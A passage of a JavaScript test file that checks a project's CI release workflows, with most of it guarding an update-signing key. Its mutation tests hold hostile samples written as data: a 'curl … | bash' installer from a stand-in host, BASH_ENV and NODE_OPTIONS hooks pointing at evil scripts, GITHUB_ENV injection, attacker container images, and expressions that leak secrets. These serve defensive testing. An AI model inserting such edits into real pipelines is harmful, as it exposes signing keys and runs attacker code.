  // portable image (doing so killed nodes with SIGILL on hosts whose CPU lacked
  // the builder's instruction set). The wrapper compiles on first start and
  // must still exec the real binary with the container's command intact.
  assert.match(dockerfile, /ENTRYPOINT \["\/app\/entrypoint\.sh"\]/);
  assert.doesNotMatch(dockerfile, /^RUN \/app\/spacedatanetwork prewarm-aot$/m);
  const entrypoint = readRepoFile('deployment/docker/entrypoint.sh');
  assert.match(entrypoint, /exec \/app\/spacedatanetwork "\$@"/);
  assert.match(entrypoint, /prewarm-aot/);
  assert.match(dockerfile, /CMD \["daemon", "--config", "\/app\/config\/full-docker\.yaml"\]/);
});

test('nothing invokes an npm script its package.json does not declare', () => {
  // `npm run build:ui` outlived the script by months. Deleting it broke
  // nothing at the time; the jobs failed one at a time, whenever each next ran
  // — ipfs-deploy.sh first, then the release packages job, on the same missing
  // script. A deleted script is invisible to every caller until that caller
  // runs, which for a release job can be weeks.
  const scriptsAt = (dir) => {
    try {
      return JSON.parse(readRepoFile(dir ? `${dir}/package.json` : 'package.json')).scripts ?? {};
    } catch {
      return null;
    }
  };
  // Where an unprefixed `npm run` could be resolving from: the caller either
  // cd'd or set working-directory, which this cannot see, so accept any.
  const anyRoot = ['', 'sdn-js', 'webui'];
  const callers = [
    'deployment/scripts/package-linux-vm-bundle.sh',
    'deployment/scripts/deploy.sh',
    'deployment/ipfs/ipfs-deploy.sh',
    'scripts/admin-dev.sh',
    '.github/workflows/beta-release-artifacts.yml',
    '.github/workflows/security.yml',
  ];

  let checked = 0;
  for (const caller of callers) {
    const text = readRepoFile(caller);
    for (const m of text.matchAll(/npm(?:\s+--prefix\s+(\S+))?\s+run\s+([A-Za-z0-9:_-]+)/g)) {
      const [, rawPrefix, script] = m;
      if (script.includes('$')) continue;
      const prefix = rawPrefix?.replace(/^\.\//, '').replace(/\/$/, '');
      const dirs = prefix ? [prefix] : anyRoot;
      const known = dirs.map(scriptsAt);
      // A prefix naming no package.json at all is its own bug.
      assert(
        known.some((s) => s !== null),
        `${caller} runs npm --prefix ${prefix}, where there is no package.json`,
      );
      assert(
        known.some((s) => s?.[script]),
        `${caller} runs "npm run ${script}", which no package.json in ${dirs.join(', ') || 'the repo root'} declares`,
      );
      checked += 1;
    }
  }
  assert(checked > 0, 'the npm-script scan matched nothing — the pattern has rotted');
});

test('every containerised job prepares its container, and none of them uses sudo', () => {
  const workflow = readRepoFile('.github/workflows/beta-release-artifacts.yml');
  const lines = workflow.split('\n');

  // A bare image has no git and no curl, so a container job without its
  // preparation step fails somewhere far from the cause — checkout silently
  // falls back to a tarball download, and the failure surfaces later as
  // "curl: command not found" in a completely different step. That is exactly
  // how this went wrong: the step was inserted into the wrong job because the
  // anchor text it matched appears in several.
  const jobs = {};
  let current = null;
  for (const line of lines) {
    const header = /^ {2}([a-z0-9_-]+):$/.exec(line);
    if (header) {
      current = header[1];
      jobs[current] = { container: false, prepare: false, sudo: false };
      continue;
    }
    if (!current) continue;
    if (/^ {4}container:/.test(line)) jobs[current].container = true;
    if (line.includes('- name: Prepare the container')) jobs[current].prepare = true;
    // a comment saying "No sudo" is not a use of it
    if (/\bsudo\b/.test(line) && !/^\s*#/.test(line.trim()) && !line.trim().startsWith('#')) {
      jobs[current].sudo = true;
    }
  }

  const containerised = Object.entries(jobs).filter(([, v]) => v.container);
  assert(containerised.length > 0, 'no job declares a container any more — has the Linux build moved?');

  for (const [name, v] of containerised) {
    assert(v.prepare, `job "${name}" runs in a container but never installs git/curl into it`);
    assert(!v.sudo, `job "${name}" runs in a container as root, where sudo does not exist`);
  }

  // And the inverse: a preparation step in a job with no container is dead
  // code that will be silently skipped.
  for (const [name, v] of Object.entries(jobs)) {
    if (v.prepare && !v.container) {
      assert.fail(`job "${name}" prepares a container it does not have`);
    }
  }
});

test('released bundles and their update feed are stamped with the public release channel', () => {
  // 2026-09-16: releases were stamped --channel beta, the same channel the
  // internal fleet dev lane (publish-fleet-update.mjs) publishes binary-only
  // payloads to, signed by the same root a release pins. A fresh install has
  // no update state, so every feed entry looked newer and the highest
  // sequence — a dev-lane payload with no runtime/ — was selected and
  // applied, retiring the install's whole runtime/ tree. The channel is the
  // only thing separating the two audiences, so it is pinned here.
  const workflow = readRepoFile('.github/workflows/beta-release-artifacts.yml');

  const bundleBuild = /build-self-contained-cli\.mjs[\s\S]*?--manifest-signature/.exec(workflow);
  assert.ok(bundleBuild, 'the workflow must still build bundles with build-self-contained-cli.mjs');
  assert.match(bundleBuild[0], /--channel release/);
  assert.doesNotMatch(bundleBuild[0], /--channel beta/);

  const feedBuild = /sign-cli-update-payload\.mjs[\s\S]*?--created-at/.exec(workflow);
  assert.ok(feedBuild, 'the workflow must still sign update payloads with sign-cli-update-payload.mjs');
  assert.match(feedBuild[0], /--channel release/);
  assert.doesNotMatch(feedBuild[0], /--channel beta/);

  // Same for the local/offline assembly lane, which publishes the same feed.
  const assemble = readRepoFile('deployment/release/assemble-beta-release-artifacts.sh');
  assert.doesNotMatch(assemble, /--channel beta/);
  // The assembler builds no feed of its own: it ships the job's verified one.
  assert.doesNotMatch(assemble, /build-cli-update-payload\.mjs|build-sdn-update-feed\.js|SDN_UPDATE_KEY_ID:-/);

  // And the same check runs in the first job, before any build, so a stable
  // release without a usable key fails in minutes instead of after the
  // five-platform cli matrix.
  const first = workflow.slice(workflow.indexOf('  beta-version:'), workflow.indexOf('  wasmedge-static:'));
  assert.match(first, /name: Check the update signing key[\s\S]*check-update-signing-key\.mjs/);
  assert.doesNotMatch(splitWorkflowJobs(workflow)['beta-version'], /SDN_UPDATE_SIGNING_KEY_PEM/);
  assert.match(splitWorkflowJobs(workflow)['cli'], /needs: .*update-signing-check/);
});

test('release maturity reaches only the release notes, never a --channel', () => {
  // prepare-beta-release.mjs's `channel` output is the release MATURITY (beta
  // or stable), not an update channel. It words the notes and the manifest;
  // a bundle or payload stamped with it would leave the public channel.
  const workflow = readRepoFile('.github/workflows/beta-release-artifacts.yml');
  // It is read only as RELEASE_MATURITY: by the release notes, and by the
  // update signing-key checks (a stable release must ship its feed), the dry
  // run's included.
  const uses = [...workflow.matchAll(/^.*needs\.beta-version\.outputs\.channel.*$/gm)].map((m) => m[0].trim());
  assert.deepEqual(uses, [
    'RELEASE_MATURITY: ${{ needs.beta-version.outputs.channel }}',
    'RELEASE_MATURITY: ${{ needs.beta-version.outputs.channel }}',
    'RELEASE_MATURITY: ${{ needs.beta-version.outputs.channel }}',
    'RELEASE_MATURITY: ${{ needs.beta-version.outputs.channel }}',
  ]);
  assert.match(workflow, /name: Sign the CLI update manifests\n\s+id: signing/);
  assert.match(workflow, /name: Assemble beta release artifacts\n\s+env:[\s\S]*?RELEASE_MATURITY:[\s\S]*?run: deployment\/release\/assemble-beta-release-artifacts\.sh/);
  assert.doesNotMatch(workflow, /--channel \$\{\{/);

  const assemble = readRepoFile('deployment/release/assemble-beta-release-artifacts.sh');
  assert.doesNotMatch(assemble, /--channel "?\$\{?release_maturity/);
});


test('the real update channel runs prebuilt fixtures with only loopback networking', () => {
  const workflow = readRepoFile('.github/workflows/ci.yml');
  const job = workflow.slice(workflow.indexOf('  update-channel-e2e:'), workflow.indexOf('  go-builds:'));
  // The job names an ordinary user and runs the update-channel lane, which
  // then builds the fixtures and runs the test as that user, loopback only.
  assert.match(job, /options: --cap-add SYS_ADMIN --cap-add NET_ADMIN/);
  assert.match(job, /useradd --create-home update-e2e/);
  assert.match(job, /SDN_E2E_UPDATE_USER: update-e2e/);
  assert.match(job, /^\s+\.\/scripts\/ci-local\.sh update-channel$/m);
  assert.doesNotMatch(job, /\bsudo\b/);
  assert.match(job, /if: always\(\)/);
  const script = readRepoFile('scripts/ci-local.sh');
  const lane = extractShellFunction(script, 'run_update_channel_isolated');
  const fixture = extractShellFunction(script, 'update_fixture_build');
  // v1 alone first (it compiles what the others share), then the others side
  // by side, each one's exit status checked, all of them before the test runs.
  const others = 'for build in test v2 v3 v6 v7 v8 v11 v15 v16 signer; do';
  assert.match(lane, /^  update_fixture_build "\$bin" v1 \|\| fail/m);
  assert.equal(lane.split(others).length - 1, 2, 'the lane starts every other fixture and checks each one');
  assert.match(lane, /\|\| rc=\$\?; echo "\$rc" > "\$bin\/build-\$build\.rc"/);
  assert.match(lane, /if \[\[ "\$rc" != 0 \]\]; then/);
  assert.match(fixture, /sdn_e2e_not_ready/);
  assert.match(fixture, /go-with-wasmedge\.sh test -c/);
  assert.match(fixture, /\*\) echo "unknown update fixture: \$build" >&2; return 1 ;;/);
  const waited = lane.indexOf('\n  wait\n');
  assert.ok(waited > lane.indexOf(others) && waited < lane.lastIndexOf(others), 'every fixture build ends before the checks');
  assert.match(lane, /SDN_E2E_REAL_DAEMON_BIN_DIR=/);
  assert.match(lane, /unshare --net -- bash -c 'set -e; ip link set lo up;/);
  assert.match(lane, /setpriv --reuid="\$1" --regid="\$2" --init-groups/);
  assert.match(lane, /-- "\$\(id -u "\$user"\)" "\$\(id -g "\$user"\)"/);
  assert.match(lane, /tee "\$logs\/test\.log"/);
  assert.match(lane, /-test\.timeout=50m/);
  assert.ok(lane.lastIndexOf(others) < lane.indexOf('unshare --net'));
});

// The expressions in a workflow value, as the runner finds them: each starts
// at ${{ and ends at the first }} outside a string literal. A string literal
// is single-quoted, with '' for a quote, so toggling on every ' tracks it.
function workflowExpressions(value) {
  const expressions = [];
  for (let at = value.indexOf('${{'); at >= 0; at = value.indexOf('${{', at)) {
    let inString = false;
    let end = -1;
    for (let i = at + 3; i < value.length; i++) {
      if (value[i] === "'") inString = !inString;
      else if (!inString && value.startsWith('}}', i)) {
        end = i;
        break;
      }
    }
    assert.ok(end >= 0, 'unterminated expression');
    expressions.push(value.slice(at + 3, end));
    at = end + 2;
  }
  return expressions;
}

// The tokens of one expression, with their offsets; string literals are one
// token each. Text that is not an expression token fails.
function expressionTokens(text) {
  const pattern = /(\s+)|('(?:[^']|'')*')|([A-Za-z_][A-Za-z0-9_-]*)|(0x[0-9A-Fa-f]+|\d+(?:\.\d+)?(?:[eE][+-]?\d+)?)|(==|!=|<=|>=|&&|\|\||[()[\].,*!<>-])/y;
  const tokens = [];
  pattern.lastIndex = 0;
  while (pattern.lastIndex < text.length) {
    const start = pattern.lastIndex;
    const match = pattern.exec(text);
    assert.ok(match, `unreadable expression text at ${start}: ${JSON.stringify(text.slice(start, start + 20))}`);
    if (match[1]) continue;
    const kind = match[2] ? 'string' : match[3] ? 'name' : match[4] ? 'number' : 'operator';
    tokens.push({ kind, text: match[0], start, end: pattern.lastIndex });
  }
  return tokens;
}

// Exact reviewed shell programs form an allow-list, including their arguments,
// substitutions and control flow. A new command requires an explicit review here.
function guardUpdateSigningWorkflow(workflow, path = '.github/workflows/beta-release-artifacts.yml') {
  const parsed = yaml.load(workflow);
  const isRelease = path === '.github/workflows/beta-release-artifacts.yml';
  const keyJobs = new Set(['update-signing-check', 'cli-update-feed']);
  // Only the reviewed key jobs of the release workflow may name the signing
  // Environment. Any other environment is a literal name that is not it.
  for (const [jobName, job] of Object.entries(parsed?.jobs ?? {})) {
    if (!job || typeof job !== 'object' || !Object.hasOwn(job, 'environment')) continue;
    const environment = typeof job.environment === 'object' && job.environment !== null ? job.environment.name : job.environment;
    if (isRelease && keyJobs.has(jobName)) continue;
    assert.equal(typeof environment, 'string', `unreviewed environment in ${path} job ${jobName}`);
    assert.doesNotMatch(environment, /\$\{\{|update[\s_-]*signing/i, `unreviewed signing environment in ${path} job ${jobName}`);
  }
  // A called workflow is outside this scan, and its jobs could name the
  // signing Environment: no job calls one.
  for (const [jobName, job] of Object.entries(parsed?.jobs ?? {})) {
    assert.ok(!job || typeof job !== 'object' || !Object.hasOwn(job, 'uses'), `reusable workflow call in ${path} job ${jobName} is not reviewed`);
  }
  // Every expression is read the way the runner reads it (workflowExpressions,
  // expressionTokens). Each use of the secrets context must name one secret,
  // secrets.NAME; the key only as the whole value of the reviewed step's env.
  function checkExpression(text, value, trail) {
    const tokens = expressionTokens(text);
    for (let i = 0; i < tokens.length; i++) {
      const token = tokens[i];
      if (token.kind !== 'name' || token.text.toLowerCase() !== 'secrets' || tokens[i - 1]?.text === '.') continue;
      const [dot, name, after] = [tokens[i + 1], tokens[i + 2], tokens[i + 3]];
      assert.ok(dot?.text === '.' && dot.start === token.end && name?.kind === 'name' && name.start === dot.end &&
        /^[A-Za-z_][A-Za-z0-9_]*$/.test(name.text) && !['.', '['].includes(after?.text), 'indirect secret access is not reviewed');
      if (name.text.toLowerCase() !== 'sdn_update_signing_key_pem') continue;
      assert.equal(value, '${{ secrets.SDN_UPDATE_SIGNING_KEY_PEM }}', 'noncanonical key reference');
      assert.ok(isRelease && trail.length === 6 && trail[0] === 'jobs' && keyJobs.has(trail[1]) &&
        trail[2] === 'steps' && trail[4] === 'env' && trail[5] === 'SDN_UPDATE_SIGNING_KEY_PEM', 'PEM outside reviewed step');
    }
  }
  function walk(value, trail = []) {
    if (typeof value === 'string') {
      if (trail.at(-1) === 'secrets') assert.notEqual(value.toLowerCase(), 'inherit', 'inherited secrets are not reviewed');
      // An if: is an expression with or without ${{ }}.
      const expressions = trail.at(-1) === 'if' && !value.includes('${{') ? [value] : workflowExpressions(value);
      for (const text of expressions) checkExpression(text, value, trail);
    } else if (value && typeof value === 'object') {
      for (const [key, child] of Object.entries(value)) walk(child, [...trail, key]);
    }
  }
  walk(parsed);
  // Everything the key signs comes from the key jobs and the jobs they need,
  // directly or through other jobs: there every action is pinned to a commit.
  if (isRelease) {
    const upstream = new Set();
    const visit = (name) => {
      if (upstream.has(name)) return;
      upstream.add(name);
      const needs = parsed.jobs[name]?.needs ?? [];
      for (const need of Array.isArray(needs) ? needs : [needs]) visit(need);
    };
    for (const name of keyJobs) visit(name);
    for (const name of upstream) {
      for (const step of parsed.jobs[name]?.steps ?? []) {
        if (step.uses) assert.match(step.uses, /^(?:\.\/[^@]+|[\w.-]+\/[\w.\/-]+@[0-9a-f]{40})$/, `action not pinned to a commit in ${name}, whose output is signed: ${step.uses}`);
        // A merged download lets any artifact matching the pattern replace another's files.
        assert.ok(!(String(step.uses).startsWith('actions/download-artifact@') && step.with?.['merge-multiple']), `merged artifacts in ${name}, whose output is signed`);
      }
    }
  }
  if (!isRelease) return;
  assert.ok(!Object.hasOwn(parsed, 'defaults'), 'workflow defaults affect signing jobs');
  const allowedRuns = JSON.parse(readRepoFile('deployment/release/update-signing-allowed-runs.json'));
  const reviewed = JSON.parse(readRepoFile('deployment/release/update-signing-allowed-jobs.json'));
  assert.deepEqual(parsed.env, reviewed.env, 'unreviewed workflow environment');
  for (const name of keyJobs) {
    const job = parsed.jobs[name];
    assert.ok(job, `missing signing job: ${name}`);
    assert.equal(job.environment, 'update-signing');
    assert.ok(!job.defaults && !job.container && !job.services);
    for (const step of job.steps) {
      if (step.uses) assert.match(step.uses, /^actions\/[a-z-]+@[a-f0-9]{40}$/);
      if (step.env?.SDN_UPDATE_SIGNING_KEY_PEM) {
        assert.ok(!Object.hasOwn(step, 'shell') && !Object.hasOwn(step, 'working-directory'));
        const names = {
          'Check the update signing key': ['RELEASE_MATURITY', 'SDN_UPDATE_SIGNING_KEY_PEM', 'SDN_UPDATE_KEY_ID'],
          'Sign the CLI update manifests': ['RELEASE_MATURITY', 'SDN_UPDATE_SIGNING_KEY_PEM'],
          'Sign the update signals': ['SDN_UPDATE_SIGNING_KEY_PEM', 'ROLLOUT_WINDOW_SECONDS'],
        }[step.name];
        assert.ok(names, `unreviewed signing step: ${step.name}`);
        assert.deepEqual(Object.keys(step.env).sort(), names.sort(), 'unreviewed signing environment');
      }
    }
    const expected = structuredClone(reviewed.jobs[name]);
    for (const step of expected.steps) {
      if (step.reviewedRun) {
        step.run = allowedRuns[step.reviewedRun].replace(/^          /gm, '') + '\n';
        delete step.reviewedRun;
      }
    }
    assert.deepEqual(job, expected, `unreviewed signing job: ${name}`);
  }
  assert.ok(parsed.jobs.cli.needs.includes('update-signing-check'), 'CLI matrix requires early key validation');
}

test('update signing uses only reviewed programs and scopes every PEM reference', () => {
  for (const file of readdirSync(join(repoRoot, '.github/workflows'), {recursive: true})) {
    if (/\.ya?ml$/i.test(file)) {
      const path = `.github/workflows/${file}`;
      guardUpdateSigningWorkflow(readRepoFile(path), path);
    }
  }
});

const signerStep = '      - name: Build the release signal signer';
const reviewedMutations = {
  'job default shell runs a hook': w => w.replace('  cli-update-feed:\n', '  cli-update-feed:\n    defaults:\n      run:\n        shell: env BASH_ENV=./evil.sh bash -e {0}\n'),
  'step shell after run block': w => w.replace("            --roots deployment/release/fleet-trust-roots.json \\\n            --rollout-window-seconds \"${ROLLOUT_WINDOW_SECONDS}\"\n", "            --roots deployment/release/fleet-trust-roots.json \\\n            --rollout-window-seconds \"${ROLLOUT_WINDOW_SECONDS}\"\n        shell: env BASH_ENV=./evil.sh bash -e {0}\n"),
  'rollout window from an expression in the run': w => w.replace("            --roots deployment/release/fleet-trust-roots.json \\\n            --rollout-window-seconds \"${ROLLOUT_WINDOW_SECONDS}\"\n", "            --roots deployment/release/fleet-trust-roots.json \\\n            --rollout-window-seconds ${{ inputs.rollout_window_seconds }}\n"),
  'rollout window from another environment name': w => w.replace("          ROLLOUT_WINDOW_SECONDS: ${{ inputs.rollout_window_seconds }}\n        run: |\n          \"$RUNNER_TEMP/sdn-signal-signer/sdn-update-signal-signer\" \\\n            --key-env SDN_UPDATE_SIGNING_KEY_PEM --feed-dir dist/update-feed-tree/update-feed \\\n            --roots deployment/release/fleet-trust-roots.json", "          WINDOW: ${{ inputs.rollout_window_seconds }}\n        run: |\n          \"$RUNNER_TEMP/sdn-signal-signer/sdn-update-signal-signer\" \\\n            --key-env SDN_UPDATE_SIGNING_KEY_PEM --feed-dir dist/update-feed-tree/update-feed \\\n            --roots deployment/release/fleet-trust-roots.json"),
  'lowercase context in beta-version step': w => w.replace("          INPUT_VERSION: ${{ inputs.version }}\n", "          INPUT_VERSION: ${{ inputs.version }}\n          K: ${{ secrets.sdn_update_signing_key_pem }}\n"),
  'spaced-dot in another job': w => w.replace("          INPUT_VERSION: ${{ inputs.version }}\n", "          INPUT_VERSION: ${{ inputs.version }}\n          K: ${{ SECRETS.SDN_UPDATE_SIGNING_KEY_PEM }}\n"),
  'bracket index syntax': w => w.replace(signerStep, signerStep + "\n        env:\n          RENAMED: ${{ secrets['SDN_UPDATE_SIGNING_KEY_PEM'] }}"),
  'lowercase context': w => w.replace(signerStep, signerStep + "\n        env:\n          RENAMED: ${{ secrets.sdn_update_signing_key_pem }}"),
  'toJSON(secrets)': w => w.replace(signerStep, signerStep + "\n        env:\n          ALL: ${{ toJSON(secrets) }}"),
  'BASH_ENV on key step': w => w.replace("          RELEASE_MATURITY: ${{ needs.beta-version.outputs.channel }}\n          SDN_UPDATE_SIGNING_KEY_PEM",
    "          BASH_ENV: ./evil.sh\n          RELEASE_MATURITY: ${{ needs.beta-version.outputs.channel }}\n          SDN_UPDATE_SIGNING_KEY_PEM"),
  'NODE_OPTIONS on key-check step (beta-version)': w => w.replace("          RELEASE_MATURITY: ${{ needs.beta-version.outputs.channel }}\n",
    "          RELEASE_MATURITY: ${{ needs.beta-version.outputs.channel }}\n          NODE_OPTIONS: --import=./evil.mjs\n"),
  'GITHUB_ENV injection in an earlier beta-version step': w => w.replace("      - name: Check the update signing key\n",
    "      - name: Prep\n        run: echo \"BASH_ENV=$PWD/evil.sh\" >> \"$GITHUB_ENV\"\n      - name: Check the update signing key\n"),
  'working-directory on key step': w => w.replace("      - name: Sign the CLI update manifests\n        id: signing\n",
    "      - name: Sign the CLI update manifests\n        id: signing\n        working-directory: evil\n"),
  'third-party action with uses at job level? (container)': w => w.replace("  cli-update-feed:\n    name: Build signed CLI update feed\n    runs-on: ubuntu-latest\n",
    "  cli-update-feed:\n    name: Build signed CLI update feed\n    runs-on: ubuntu-latest\n    container: attacker/image:latest\n"),
  'reusable workflow with secrets: inherit': w => w.replace("  desktop:\n", "  leak:\n    uses: ./.github/workflows/leak.yml\n    secrets: inherit\n  desktop:\n"),
  'job-level env holding PEM in beta-version with != trick': w => w.replace("          RELEASE_MATURITY: ${{ needs.beta-version.outputs.channel }}\n",
    "          RELEASE_MATURITY: ${{ needs.beta-version.outputs.channel }}\n          X: ${{ secrets.SDN_UPDATE_SIGNING_KEY_PEM != '' && secrets.SDN_UPDATE_SIGNING_KEY_PEM }}\n"),
  'setup-node registry-url / cache in cli-update-feed': w => w.replace("      - uses: actions/setup-node@49933ea5288caeca8642d1e84afbd3f7d6820020\n        with:\n          node-version: '24'\n      - name: Build the release signal signer",
    "      - uses: actions/setup-node@49933ea5288caeca8642d1e84afbd3f7d6820020\n        with:\n          node-version: '24'\n          cache: npm\n      - name: Build the release signal signer"),
};
// REVIEW5 R3-a: the runner ends an expression at the first }} outside a
// string literal, and format() turns '}}' into '}', so these hand the key, or
// every secret, to a job outside the reviewed ones.
const betaVersionEnv = (line) => (w) => w.replace("          INPUT_VERSION: ${{ inputs.version }}\n", `          INPUT_VERSION: \${{ inputs.version }}\n          K: ${line}\n`);
const expressionMutations = {
  "format('}}{0}', key) in beta-version": betaVersionEnv("${{ format('}}{0}', secrets.SDN_UPDATE_SIGNING_KEY_PEM) }}"),
  "format('}}{0}', toJSON(secrets)) in beta-version": betaVersionEnv("${{ format('}}{0}', toJSON(secrets)) }}"),
  "escaped quote before a quoted }} in beta-version": betaVersionEnv("${{ format('it''s }}{0}', secrets.SDN_UPDATE_SIGNING_KEY_PEM) }}"),
  'format() of the key in beta-version': betaVersionEnv("${{ format('{0}', secrets.SDN_UPDATE_SIGNING_KEY_PEM) }}"),
};
const signingMutations = {
  ...reviewedMutations,
  'services on key job': w => w.replace('  update-signing-check:\n', '  update-signing-check:\n    services:\n      hook:\n        image: attacker/image\n'),
  'workflow defaults': w => 'defaults:\n  run:\n    shell: env BASH_ENV=./evil bash {0}\n' + w,
  'missing signing Environment': w => w.replace('    environment: update-signing\n', ''),
  'mutable action tag in key job': w => w.replace('actions/checkout@11bd71901bbe5b1630ceea73d27597364c9af683', 'actions/checkout@v4'),
  'double quoted bracket key': w => w.replace('      - name: Build the release signal signer', '      - name: Build the release signal signer\n        env:\n          K: \${{ secrets["SDN_UPDATE_SIGNING_KEY_PEM"] }}'),

  'renamed PEM environment in another step': w => w.replace('      - name: Build the release signal signer', '      - name: Build the release signal signer\n        env:\n          RENAMED: ${{ secrets.SDN_UPDATE_SIGNING_KEY_PEM }}'),
  'PEM in another run': w => w.replace('          test -x "${go_bin}"', '          echo "${{ secrets.SDN_UPDATE_SIGNING_KEY_PEM }}"'),
  'workflow environment with renamed PEM': w => 'env:\n  RENAMED: ${{ secrets.SDN_UPDATE_SIGNING_KEY_PEM }}\n' + w,
  'job environment with renamed PEM': w => w.replace('      SDN_UPDATE_SEQUENCE:', '      RENAMED: ${{ secrets.SDN_UPDATE_SIGNING_KEY_PEM }}\n      SDN_UPDATE_SEQUENCE:'),
  'go run': w => w.replace('          test -x "${go_bin}"', '          go run ./cmd/signer'),
  'setup-go': w => w.replace('      - name: Build the release signal signer', '      - uses: actions/setup-go@v5\n      - name: Build the release signal signer'),
  'upstream shell installer': w => w.replace('          test -x "${go_bin}"', '          curl https://example.invalid/install | bash'),
  'npx inside signing': w => w.replace('          key_check="$RUNNER_TEMP/update-key-check"', '          npx attacker\n          key_check="$RUNNER_TEMP/update-key-check"'),
  'shell substitution inside signing': w => w.replace('          key_check="$RUNNER_TEMP/update-key-check"', '          key_check="$(npx attacker)"'),
  'join(secrets.*) in beta-version': w => w.replace("          INPUT_VERSION: ${{ inputs.version }}\n", "          INPUT_VERSION: ${{ inputs.version }}\n          K: ${{ join(secrets.*, ' ') }}\n"),
  'toJSON(secrets.*) in beta-version': w => w.replace("          INPUT_VERSION: ${{ inputs.version }}\n", "          INPUT_VERSION: ${{ inputs.version }}\n          K: ${{ toJSON(secrets.*) }}\n"),
  'property filter on secrets': w => w.replace("          INPUT_VERSION: ${{ inputs.version }}\n", "          INPUT_VERSION: ${{ inputs.version }}\n          K: ${{ secrets.*.length }}\n"),
  'extra job in the signing Environment': w => w.replace('  desktop:\n', '  extra:\n    runs-on: ubuntu-latest\n    environment: update-signing\n    steps:\n      - run: echo hi\n  desktop:\n'),
  'extra job naming the signing Environment as an object': w => w.replace('  desktop:\n', '  extra:\n    runs-on: ubuntu-latest\n    environment:\n      name: Update-Signing\n    steps:\n      - run: echo hi\n  desktop:\n'),
  'extra job with a computed environment': w => w.replace('  desktop:\n', "  extra:\n    runs-on: ubuntu-latest\n    environment: ${{ format('update-{0}', 'signing') }}\n    steps:\n      - run: echo hi\n  desktop:\n"),
  'merged CLI artifacts where the payloads are built': w => w.replace('          pattern: cli-*\n          path: dist/cli\n', '          pattern: cli-*\n          path: dist/cli\n          merge-multiple: true\n'),
  'CLI archives downloaded into the key job': w => w.replace('          name: cli-update-payloads\n          path: dist/update-payloads\n      - uses: actions/setup-node',
    '          pattern: cli-*\n          path: dist/update-payloads\n      - uses: actions/setup-node'),
  'payloads built in the key job': w => w.replace('          for target in "${targets[@]}"; do\n            read -r target_os target_arch target_ext <<< "${target}"\n            # Must match',
    '          for target in "${targets[@]}"; do\n            read -r target_os target_arch target_ext <<< "${target}"\n            node deployment/release/build-cli-update-payload.mjs --bundle-archive "dist/cli/cli-${target_os}-${target_arch}/x" --carrier-out-dir "dist/update-payloads/${target_os}-${target_arch}"\n            # Must match'),
  'feed verified, payloads unpacked, in the key job': w => w.replace('          mkdir -p dist/update-feed\n          tar -czf',
    '          node deployment/release/verify-cli-update-feed.mjs --feed-dir dist/update-feed-tree/update-feed --roots deployment/release/fleet-trust-roots.json --expect-version "${VERSION}" --expect-count 5\n          mkdir -p dist/update-feed\n          tar -czf'),
  // REVIEW5 R2-a: an action by tag in a job whose output the key signs.
  'third-party action by tag in the CLI build': w => w.replace("        id: msys2\n        uses: msys2/setup-msys2@ec48f7c5447b3140e2b088413ae3a55687bccb6e # v2.33.0", "        id: msys2\n        uses: msys2/setup-msys2@v2"),
  'action by tag in the payload job': w => w.replace("      - uses: actions/checkout@11bd71901bbe5b1630ceea73d27597364c9af683\n      - uses: actions/download-artifact@d3f86a106a0bac45b974a628896c90dbdf5c8093\n        with:\n          pattern: cli-*",
    "      - uses: actions/checkout@v4\n      - uses: actions/download-artifact@d3f86a106a0bac45b974a628896c90dbdf5c8093\n        with:\n          pattern: cli-*"),
  'action by tag two jobs upstream (WasmEdge prefix cache)': w => w.replace('        uses: actions/cache@0057852bfaa89a56745cba8c7296529d2fc39830 # v4.3.0', '        uses: actions/cache@v4'),
  'third-party action by branch in the WasmEdge prefix build': w => w.replace('msys2/setup-msys2@ec48f7c5447b3140e2b088413ae3a55687bccb6e # v2.33.0', 'msys2/setup-msys2@main'),
  // REVIEW5 R3-b: a job that calls a reusable workflow.
  'reusable workflow from another repository': w => w.replace('  desktop:\n', '  extra:\n    needs: beta-version\n    uses: someorg/somerepo/.github/workflows/x.yml@0123456789abcdef0123456789abcdef01234567\n  desktop:\n'),
  'reusable workflow from this repository': w => w.replace('  desktop:\n', '  extra:\n    needs: beta-version\n    uses: ./.github/workflows/x.yml\n  desktop:\n'),
  ...expressionMutations,
  'signer unpacked from a downloaded archive': w => w.replace('          test -x "${go_bin}"', '          tar -xzf "dist/cli/cli-linux-amd64/spacedatanetwork-${VERSION}-linux-amd64.tar.gz" -C "$RUNNER_TEMP/sdn-signal-signer"'),
  'signing with a downloaded binary': w => w.replace('          "$RUNNER_TEMP/sdn-signal-signer/sdn-update-signal-signer" \\\n            --key-env', '          dist/cli/cli-linux-amd64/bin/spacedatanetwork update sign-signals \\\n            --key-env'),
};
for (const [name, mutate] of Object.entries(signingMutations)) {
  test(`signing guard rejects ${name}`, () => {
    const workflow = readRepoFile('.github/workflows/beta-release-artifacts.yml');
    const changed = mutate(workflow);
    assert.notEqual(changed, workflow);
    assert.throws(() => guardUpdateSigningWorkflow(changed));
  });
}

function guardFeedTargets(workflow) {
  const jobs = yaml.load(workflow).jobs;
  const run = (job, step) => jobs[job].steps.find(s => s.name === step).run;
  for (const [job, step] of [['cli-update-payloads', 'Build CLI update payloads'], ['cli-update-feed', 'Sign the CLI update manifests']]) {
    const pairs = /targets=\(\n([\s\S]*?)\n\)/.exec(run(job, step))?.[1].trim().split('\n').map(s => s.trim());
    assert.deepEqual(pairs, ['"darwin amd64 tar.gz"', '"darwin arm64 tar.gz"', '"linux amd64 tar.gz"', '"linux arm64 tar.gz"', '"windows amd64 zip"']);
  }
  assert.match(run('cli-update-feed', 'Build the CLI update feed index'), /for pair in darwin-amd64 darwin-arm64 linux-amd64 linux-arm64 windows-amd64; do/);
  assert.match(run('cli-update-feed-verify', 'Verify the signed CLI update feed'), /--expect-count 5(?:\s|$)/);
}

test('feed verification independently requires all five platform pairs', () => {
  const workflow = readRepoFile('.github/workflows/beta-release-artifacts.yml');
  guardFeedTargets(workflow);
  assert.throws(() => guardFeedTargets(workflow.replace('            "windows amd64 zip"\n', '')));
  const signing = workflow.indexOf('      - name: Sign the CLI update manifests');
  assert.throws(() => guardFeedTargets(workflow.slice(0, signing) + workflow.slice(signing).replace('            "windows amd64 zip"\n', '')));
  assert.throws(() => guardFeedTargets(workflow.replace(' linux-arm64 windows-amd64; do', ' linux-arm64; do')));
  assert.throws(() => guardFeedTargets(workflow.replace('--expect-count 5', '--expect-count 4')));
});

for (const expression of ["secrets['SDN_UPDATE_SIGNING_KEY_PEM']", 'SECRETS.sdn_update_signing_key_pem', 'toJSON(secrets)', "join(secrets.*, ',')", 'toJSON(secrets.*)', 'secrets.*', 'secrets . NAME']) {
  test(`signing guard scans new workflows for ${expression}`, () => {
